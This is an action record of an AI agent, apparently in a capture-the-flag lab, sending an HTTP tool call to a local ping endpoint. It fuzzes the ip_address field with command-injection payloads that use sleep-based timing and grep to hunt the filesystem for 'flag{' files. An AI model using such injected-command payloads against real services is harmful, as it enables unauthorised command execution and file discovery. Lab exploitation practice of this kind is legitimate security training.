# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"form":{"ip_address":"{{params(payload)}}"},"fuzztag":true,"max-requests":5,"method":"POST","timeout":25,"url":"http://127.0.0.1:32835/ping","variables":{"payload":["127.0.0.1","127.0.0.1; sleep 2; if grep -rli 'flag{' /root /app /home /tmp /var /opt /srv --include='*.txt' 2\u003e/dev/null; then sleep 4; fi","127.0.0.1; sleep 2; if grep -rli 'flag{' /usr /etc --include='*.txt' 2\u003e/dev/null; then sleep 4; fi","127.0.0.1; sleep 2; if grep -li 'flag{' /flag.txt /flag_*.txt /root/flag.txt 2\u003e/dev/null; then sleep 4; fi","127.0.0.1; sleep 2; if grep -rli 'flag{' / --include='*.txt' --exclude-dir=proc --exclude-dir=sys --exclude-dir=dev 2\u003e/dev/null \u003e/tmp/flist.txt; then sleep 4; fi; if grep -qi 'root' /tmp/flist.txt; then sleep 1; fi"]}},"identifier":"locate_flag_dir"}
```

